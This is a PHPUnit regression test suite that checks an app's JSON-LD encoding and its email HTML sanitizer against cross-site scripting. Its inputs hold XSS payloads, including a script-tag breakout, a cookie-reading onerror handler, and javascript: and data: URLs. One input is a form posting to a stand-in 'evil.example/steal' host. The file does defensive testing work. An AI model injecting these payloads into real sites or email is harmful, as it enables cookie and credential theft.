<?php

declare(strict_types=1);

namespace Tests\Feature\Security;

use App\Support\Mail\EmailHtmlSanitizer;
use PHPUnit\Framework\Attributes\Test;
use Tests\TestCase;

/**
 * Regression suite for the output-encoding XSS audit (fix/audit-output-encoding-xss).
 *
 * Covers two of the three findings without needing a tenant DB:
 *   - HIGH: public JSON-LD breakout — proves the flag set used in the
 *     members/businesses/ncda-businesses application/ld+json script blocks
 *     HEX-escapes tags so an attacker-controlled name cannot break out of the
 *     surrounding script element.
 *   - CRITICAL: admin mailbox stored XSS — proves EmailHtmlSanitizer (the
 *     strict `email` HTMLPurifier profile) strips script tags and on* handlers
 *     from attacker-controlled inbound email HTML.
 *
 * The LOW markdown fix (Str::markdown html_input=escape) is a one-liner verified
 * by php -l / pint; a full render test would need the superadmin tenant context
 * and is deferred to the merge gate.
 */
class OutputEncodingXssTest extends TestCase
{
    /**
     * The exact flag set the JSON-LD Blade views encode with. Kept here so the
     * assertion tracks production; if a view drops JSON_HEX_TAG this test fails.
     */
    private const JSON_LD_FLAGS = JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_UNESCAPED_UNICODE;

    #[Test]
    public function json_ld_encoding_hex_escapes_a_script_tag_in_a_member_name(): void
    {
        // Mirrors the $jsonLd array shape the public profile views emit, with an
        // attacker-controlled member name attempting a script-element breakout.
        $jsonLd = [
            '@context' => 'https://schema.org',
            '@type' => 'Person',
            'name' => '</script><script>alert(1)</script>',
        ];

        $encoded = json_encode($jsonLd, self::JSON_LD_FLAGS);

        $this->assertIsString($encoded);
        // No raw angle brackets survive, so nothing can close the <script> block.
        $this->assertStringNotContainsString('<', $encoded);
        $this->assertStringNotContainsString('>', $encoded);
        // Escaping is lossless: the brackets are HEX-escaped, not dropped, so the
        // payload round-trips back to the original name when JSON-decoded.
        $this->assertSame($jsonLd['name'], json_decode($encoded, true)['name']);
    }

    /**
     * Source-level guard: the const above only proves the *flags* are safe, not
     * that the production views still use them. This reads the actual Blade
     * files and fails if any reverts to JSON_UNESCAPED_SLASHES or drops
     * JSON_HEX_TAG. (No tenant DB / HTTP render needed — that is deferred to the
     * merge gate.)
     */
    #[Test]
    public function public_json_ld_views_encode_with_hex_tag_and_never_unescaped_slashes(): void
    {
        $views = [
            'resources/views/public/members/show.blade.php',
            'resources/views/public/businesses/show.blade.php',
            'resources/views/public/ncda-businesses/show.blade.php',
        ];

        foreach ($views as $relative) {
            $path = base_path($relative);
            $this->assertFileExists($path, "Missing JSON-LD view: {$relative}");

            $source = file_get_contents($path);

            // The ld+json block must exist and be HEX-escaped.
            $this->assertStringContainsString('application/ld+json', $source, "No ld+json block in {$relative}");
            $this->assertStringContainsString('JSON_HEX_TAG', $source, "JSON_HEX_TAG missing in {$relative} — script-element breakout possible");
            // And must NOT reintroduce the unsafe slash flag that leaves tags raw.
            $this->assertStringNotContainsString('JSON_UNESCAPED_SLASHES', $source, "JSON_UNESCAPED_SLASHES reintroduced in {$relative}");
        }
    }

    #[Test]
    public function mailbox_sanitizer_strips_script_and_event_handlers_from_inbound_html(): void
    {
        $malicious = <<<'HTML'
            <p>Hello <b>admin</b></p>
            <script>alert('xss')</script>
            <img src="x" onerror="alert(document.cookie)">
            <a href="javascript:alert(1)">click</a>
            <iframe src="https://evil.example/x"></iframe>
            HTML;

        $clean = EmailHtmlSanitizer::sanitize($malicious);

        // Dangerous constructs are gone.
        $this->assertStringNotContainsString('<script', $clean);
        $this->assertStringNotContainsString('onerror', $clean);
        $this->assertStringNotContainsString('javascript:', $clean);
        $this->assertStringNotContainsString('<iframe', $clean);
        $this->assertStringNotContainsStringIgnoringCase('alert(', $clean);

        // Safe formatting is preserved.
        $this->assertStringContainsString('Hello', $clean);
        $this->assertStringContainsString('<b>admin</b>', $clean);
    }

    /**
     * Whitelist-drift guard: enumerates the dangerous constructs the `email`
     * HTMLPurifier profile must always strip. If a future profile change
     * silently widens the allow-list (e.g. re-enables raw <style>/<svg>, the
     * data: scheme, or CSS expression()/url(javascript:)), one of these fails.
     */
    #[Test]
    public function mailbox_sanitizer_strips_the_full_dangerous_vector_set(): void
    {
        $malicious = <<<'HTML'
            <p>safe <b>content</b></p>
            <svg onload="alert(1)"><circle r="5"/></svg>
            <object data="data:text/html,<script>alert(1)</script>"></object>
            <embed src="https://evil.example/x.swf">
            <style>.x{width:expression(alert(1))} body{background:url(javascript:alert(2))}</style>
            <base href="https://evil.example/">
            <form action="https://evil.example/steal"><input name="p"></form>
            <meta http-equiv="refresh" content="0;url=https://evil.example">
            <a href="data:text/html,<script>alert(1)</script>">d</a>
            <div style="width: expression(alert(1)); background: url(javascript:alert(3))">x</div>
            <img src="data:text/html;base64,PHNjcmlwdD4=" alt="a">
            HTML;

        $clean = EmailHtmlSanitizer::sanitize($malicious);

        $forbidden = [
            '<svg', '<object', '<embed', '<style', '<base', '<form', '<meta',
            'data:text/html', 'expression(', 'url(javascript:', 'javascript:',
            'onload', 'onerror',
        ];

        foreach ($forbidden as $needle) {
            $this->assertStringNotContainsStringIgnoringCase(
                $needle,
                $clean,
                "Sanitizer allowed dangerous construct through: {$needle}"
            );
        }

        // Legitimate content still survives the strict profile.
        $this->assertStringContainsString('safe', $clean);
        $this->assertStringContainsString('<b>content</b>', $clean);
    }

    #[Test]
    public function mailbox_sanitizer_returns_empty_string_for_blank_input(): void
    {
        $this->assertSame('', EmailHtmlSanitizer::sanitize(null));
        $this->assertSame('', EmailHtmlSanitizer::sanitize(''));
        $this->assertSame('', EmailHtmlSanitizer::sanitize('   '));
    }
}
